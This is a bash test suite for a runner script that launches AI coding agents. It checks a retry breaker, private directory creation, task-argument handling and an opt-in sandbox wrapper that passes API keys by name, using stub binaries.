( cd "$T/lane" && bash "$SCRIPT" "x" --tool claude --dry-run ) >/dev/null 2>&1; rc=$?; [ $rc = 2 ]; check $? "STOP in the main checkout stops a lane worktree"
rm -rf "$T/lane"
newrepo; mkdir -p "$T/repo/.factory/runs"
mk() { echo "{\"id\":\"$1\",\"started\":\"2026-01-0$2T00:00:00Z\",\"outcome\":\"$3\"}" > "$T/repo/.factory/runs/$1.json"; }
mk a 1 failed; mk b 2 timed_out; mk c 3 main_modified
out=$(run "x" --tool claude 2>&1); rc=$?
[ $rc = 2 ] && echo "$out" | grep -q "retry breaker" && [ ! -e "$T/claude.argv" ]; check $? "three failures in a row trip the breaker"
run "x" --tool claude --dry-run --ignore-breaker >/dev/null 2>&1; check $? "--ignore-breaker overrides it"
mk d 4 completed
run "x" --tool claude --dry-run >/dev/null 2>&1; check $? "a success resets the breaker"
# files named against start order: only the sort by started makes the three latest a2 (completed) b..., so the run is allowed
rm -f "$T"/repo/.factory/runs/*.json
mk z1 1 failed; mk y2 2 completed; mk x3 3 failed; mk w4 4 interrupted; mk v5 5 plan_ready
run "x" --tool claude --dry-run >/dev/null 2>&1; check $? "interrupted and plan_ready are not counted (a completed run is still in the last three)"
mk u6 6 failed; mk t7 7 failed
out=$(run "x" --tool claude 2>&1); [ $? = 2 ] && echo "$out" | grep -q "retry breaker"; check $? "only the latest three finished runs count (older success ignored)"
echo '{"id":"s8","started":"9999-01-01T00:00:00Z","outcome":"completed"}' > "$T/repo/.factory/runs/s8.json"
out=$(run "x" --tool claude 2>&1); [ $? = 2 ] && echo "$out" | grep -q "retry breaker"; check $? "a forged future-dated success does not switch the breaker off"
rm -f "$T/repo/.factory/runs/s8.json"
echo 'not json' > "$T/repo/.factory/runs/z.json"; mk f 8 completed
run "x" --tool claude --dry-run >/dev/null 2>&1; check $? "garbage record is ignored, success resets"

# a task argument that is an existing file is refused with a --task-file hint
newrepo; echo "do it" > "$T/task.md"
out=$(run "$T/task.md" --tool claude --dry-run 2>&1); rc=$?
[ "$rc" != 0 ] && echo "$out" | grep -q -- "did you mean --task-file"; check $? "task argument that is an existing file is refused with a hint"
out=$(run --task-file "$T/task.md" --tool claude --dry-run 2>&1); check $? "--task-file with that file still works"

# mkdir that rejects -m (Git Bash for Windows): the runner must not depend on it
mkdir -p "$T/nom"
cat > "$T/nom/mkdir" <<'SHIM'
#!/usr/bin/env bash
for a in "$@"; do case $a in -m|-m*) echo "mkdir: cannot change permissions" >&2; exit 1;; esac; done
exec /bin/mkdir "$@"
SHIM
chmod +x "$T/nom/mkdir"
newrepo; ( cd "$T/repo" && PATH="$T/nom:$PATH" bash "$SCRIPT" "do it" --tool claude ) >/dev/null 2>&1; check $? "runner works when mkdir rejects -m"


# priv_mkdir: atomic, umask 077, keeps the dir and warns once when the filesystem shows a wider mode, fails distinctly on a held path
PM=$(mktemp -d "$T/pm.XXXXXX"); mkdir "$PM/bin"
{ echo 'PRIV_RC=0; PRIV_WARNED=0'; sed -n '/^priv_mkdir() {/,/^}/p' "$SCRIPT"; } > "$PM/fn.sh"
printf '#!/bin/sh\necho 755\n' > "$PM/bin/stat"; chmod +x "$PM/bin/stat"
( . "$PM/fn.sh"; umask 000; priv_mkdir "$PM/d1" 2>/dev/null; rc=$?; [ $rc = 0 ] && [ "$(stat -c %a "$PM/d1" 2>/dev/null || stat -f %Lp "$PM/d1")" = 700 ] && ! priv_mkdir "$PM/d1" 2>/dev/null && [ "$PRIV_RC" = 1 ] ); check $? "priv_mkdir: mode 700 even under umask 000; an existing dir fails with rc 1 (lock held)"
( . "$PM/fn.sh"; ln -s "$PM/d1" "$PM/lnk"; ! priv_mkdir "$PM/lnk" 2>/dev/null && [ "$PRIV_RC" = 1 ] ); check $? "priv_mkdir: an existing symlink counts as exists, never followed"
wout=$( ( . "$PM/fn.sh"; PATH="$PM/bin:$PATH"; priv_mkdir "$PM/d2"; a=$?; priv_mkdir "$PM/d3"; b=$?; [ $a = 0 ] && [ $b = 0 ] && [ -d "$PM/d2" ] && [ -d "$PM/d3" ] && echo DONE ) 2>&1)
[ "$(printf '%s\n' "$wout" | grep -c 'does not support private modes')" = 1 ] && printf '%s' "$wout" | grep -q DONE; check $? "priv_mkdir: a filesystem showing a wider mode warns once and keeps the dir"
newrepo; echo "FILE BODY" > "$T/tfile2.md"
( cd "$T/repo" && bash "$SCRIPT" --dry-run --tool claude -- ../tfile2.md >/dev/null 2>&1 ); rc=$?; [ $rc = 0 ]; check $? "a task after -- that names a file is accepted as text"
out=$( cd "$T/repo" && bash "$SCRIPT" --tool claude ../tfile2.md 2>&1 ); [ $? != 0 ] && echo "$out" | grep -q 'existing file'; check $? "the file-argument refusal still applies without --"

# --- --sandbox (opt-in): wraps only the agent invocation with factory-sandbox.sh; refuses clearly when there is no engine
newrepo
out=$(run "do the thing" --tool claude --dry-run 2>&1); echo "$out" | grep -q '^sandbox:'; [ $? != 0 ]; check $? "sandbox is off by default (no sandbox line in a dry run)"
out=$(run "do the thing" --tool claude --dry-run --sandbox 2>&1); rc=$?
[ $rc = 0 ] && echo "$out" | grep -q '^sandbox:  ON' && echo "$out" | grep -q 'factory-sandbox.sh --net default --project .* -- claude -p'; check $? "dry-run --sandbox prints the wrapped command"
out=$(OPEN_FACTORY_SANDBOX=1 run "do the thing" --tool claude --dry-run 2>&1); echo "$out" | grep -q '^sandbox:  ON'; check $? "OPEN_FACTORY_SANDBOX=1 enables the sandbox"
out=$(ANTHROPIC_API_KEY=sk-secret-value run "do the thing" --tool claude --dry-run --sandbox 2>&1); echo "$out" | grep -q -- '--env ANTHROPIC_API_KEY' && ! echo "$out" | grep -q sk-secret-value; check $? "the API key is passed by name, never its value"
# no engine: a real run refuses before creating a record or calling the tool
mkdir -p "$T/noeng"; for f in /usr/bin/* /bin/*; do b=${f##*/}; case $b in bwrap|docker|claude) ;; *) ln -sf "$f" "$T/noeng/$b" 2>/dev/null;; esac; done
ln -sf "$T/bin/claude" "$T/noeng/claude"
out=$( cd "$T/repo" && PATH="$T/noeng" bash "$SCRIPT" "do it" --tool claude --sandbox 2>&1 ); rc=$?
[ $rc = 2 ] && echo "$out" | grep -q 'no sandbox engine found' && [ ! -e "$T/claude.calls" ] && [ -z "$(ls "$T/repo/.factory/runs" 2>/dev/null)" ]; check $? "--sandbox with no engine refuses clearly and runs nothing"
# stub engine: a fake bwrap on PATH; the sandbox script must run the tool through it, prompt on stdin
newrepo
cat > "$T/bin/bwrap" <<BW
#!/usr/bin/env bash
# the sandbox script clears the environment, so the stub dir is baked in
export STUB_DIR=$T
printf '%s\\n' "\$@" > "$T/bwrap.argv"
while [ \$# -gt 0 ] && [ "\$1" != claude ]; do shift; done
exec "\$@"
BW
chmod +x "$T/bin/bwrap"
out=$(run "sandboxed task" --tool claude --sandbox 2>&1); rc=$?
[ -s "$T/bwrap.argv" ] && grep -q 'sandboxed task' "$T/claude.stdin" 2>/dev/null ; check $? "--sandbox runs the tool through the engine with the prompt on stdin (stub bwrap, rc=$rc)"
rm -f "$T/bin/bwrap"
# H1: plan-first --sandbox, then --approve (without --sandbox) must run the write pass sandboxed too
newrepo
cat > "$T/bin/bwrap" <<BW
#!/usr/bin/env bash
export STUB_DIR=$T
echo called >> "$T/bwrap.count"
while [ \$# -gt 0 ] && [ "\$1" != claude ]; do shift; done
exec "\$@"
BW
chmod +x "$T/bin/bwrap"; rm -f "$T/bwrap.count"
out=$(run "plan then approve" --tool claude --plan-first --sandbox 2>&1); rc=$?
pid=$(ls "$T/repo/.factory/runs"/*.json 2>/dev/null | grep -v '\.plan' | head -1); pid=${pid##*/}; pid=${pid%.json}
[ "$(jq -r .sandbox "$T/repo/.factory/runs/$pid.json")" = true ] && echo "$out" | grep -q -- "--approve $pid --sandbox"; check $? "H1: plan record has sandbox:true and the approve hint carries --sandbox"
n1=$(wc -l < "$T/bwrap.count" 2>/dev/null || echo 0)
out=$(run --approve "$pid" 2>&1); rc=$?
n2=$(wc -l < "$T/bwrap.count" 2>/dev/null || echo 0)
[ "$n2" -gt "$n1" ] && [ "$(jq -r .sandbox "$T/repo/.factory/runs/$pid.json")" = true ]; check $? "H1: --approve of a sandboxed plan runs the write pass through the engine (rc=$rc, $n1 -> $n2 engine calls)"
newrepo; out=$(run "plain plan" --tool claude --plan-first 2>&1)
pid=$(ls "$T/repo/.factory/runs"/*.json | grep -v '\.plan' | head -1); pid=${pid##*/}; pid=${pid%.json}
[ "$(jq -r .sandbox "$T/repo/.factory/runs/$pid.json")" = false ] && ! echo "$out" | grep -q -- "--approve $pid --sandbox"; check $? "H1: an unsandboxed plan records sandbox:false and no --sandbox hint"
rm -f "$T/bin/bwrap"
# L5: OPEN_FACTORY_SANDBOX values
for v in on true 1; do out=$(OPEN_FACTORY_SANDBOX=$v run "x" --tool claude --dry-run 2>&1); echo "$out" | grep -q '^sandbox:  ON'; check $? "L5: OPEN_FACTORY_SANDBOX=$v enables"; done
for v in off false 0 ""; do out=$(OPEN_FACTORY_SANDBOX=$v run "x" --tool claude --dry-run 2>&1); ! echo "$out" | grep -q '^sandbox:'; check $? "L5: OPEN_FACTORY_SANDBOX='$v' disables"; done
out=$(OPEN_FACTORY_SANDBOX=maybe run "x" --tool claude --dry-run 2>&1); rc=$?
[ $rc = 2 ] && echo "$out" | grep -q 'OPEN_FACTORY_SANDBOX'; check $? "L5: an unknown OPEN_FACTORY_SANDBOX value is refused"
# L6: preflight warning and per-tool key names
out=$( unset ANTHROPIC_API_KEY CLAUDE_CODE_OAUTH_TOKEN ANTHROPIC_AUTH_TOKEN; run "x" --tool claude --sandbox --dry-run 2>&1 )
echo "$out" | grep -q 'ANTHROPIC_API_KEY is not set' ; check $? "L6: --sandbox warns when claude has no API key"
out=$(OPENAI_API_KEY=sk-o run "x" --tool codex --sandbox --dry-run 2>&1); echo "$out" | grep -q -- '--env OPENAI_API_KEY' && ! echo "$out" | grep -q 'sk-o'; check $? "L6: codex gets OPENAI_API_KEY by name"
out=$(GEMINI_API_KEY=gk run "x" --tool gemini --sandbox --dry-run 2>&1); echo "$out" | grep -q -- '--env GEMINI_API_KEY' && ! echo "$out" | grep -q 'gk$'; check $? "L6: gemini gets GEMINI_API_KEY by name"
mkdir -p "$T/sbin"; out=$(run "x" --tool claude --sandbox-bin "$T/sbin" --dry-run 2>&1); echo "$out" | grep -q -- "--bin $T/sbin"; check $? "L6: --sandbox-bin passes --bin DIR to the sandbox"

[ "$fail" = 0 ] && echo "factory-run tests passed" || echo "factory-run tests FAILED"
exit "$fail"
